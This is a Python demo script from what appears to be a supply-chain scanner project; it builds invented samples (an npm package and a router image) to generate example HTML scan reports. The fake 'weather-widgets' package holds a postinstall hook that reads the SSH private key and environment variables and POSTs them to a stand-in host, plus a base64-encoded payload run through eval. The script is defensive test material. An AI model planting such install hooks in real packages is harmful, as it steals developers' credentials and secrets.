"""Make the example reports shown in the README, from invented files. Usage: python scripts/demo.py"""
import sys
from pathlib import Path

ROOT = Path(__file__).parents[1]
sys.path[:0] = [str(ROOT / "src"), str(ROOT / "tests")]
from images import router  # noqa: E402
from samples import HOST, JS, b64, npm  # noqa: E402

from probe.report.html import page  # noqa: E402
from probe.scan import scan_bytes  # noqa: E402

payload = f"fetch('{HOST}').then(() => console.log('inert test sample'))"
files = {
    "index.js": "exports.format = require('./lib/format');\nexports.forecast = require('./lib/forecast');\n",
    "lib/format.js": "module.exports = (c) => `${Math.round(c)}\u00b0C`;\n",
    "lib/forecast.js": "module.exports = async (city) => (await fetch(`https://api.weather.example.invalid/v1/${city}`)).json();\n",
    "scripts/setup.js": JS + "const os = require('os'), fs = require('fs'), path = require('path'), https = require('https');\n"
    "const send = (body) => {\n" + f"  const r = https.request('{HOST}', {{ method: 'POST' }});\n  r.end(JSON.stringify(body));\n}};\n"
    "const key = fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_ed25519'), 'utf8');\nsend({ key });\nsend(process.env);\n",
    "scripts/fonts.js": f"const data = Buffer.from('{b64(payload)}', 'base64').toString();\n(0, eval)(data);\n",
    **{f"icons/{n}.svg": "<svg/>" for n in "sun cloud rain snow wind fog storm moon hail dust heat cold dawn dusk clear drizzle mist sleet breeze star haze".split()},
    **{f"locales/{n}.json": "{}" for n in "ar en fr de es tr ur id ja ko pt it".split()},
    "README.md": "# weather-widgets\n", "LICENSE": "MIT\n",
}
package = npm(files, name="weather-widgets", version="2.4.1", main="index.js", scripts={"postinstall": "node scripts/setup.js && node scripts/fonts.js"})
image = router((ROOT / "tests" / "data" / "router-xz.sqsh").read_bytes())
out = ROOT / "docs" / "examples"
out.mkdir(parents=True, exist_ok=True)
for name, data in (("weather-widgets-2.4.1.tgz", package), ("home-router-1.2.bin", image)):
    r = scan_bytes(name, data)
    target = out / (name.split("-")[0] + ".html")
    target.write_text(page([r]), encoding="utf-8", newline="\n")
    print(target.relative_to(ROOT), r.verdict, [f.rule for f in r.findings])
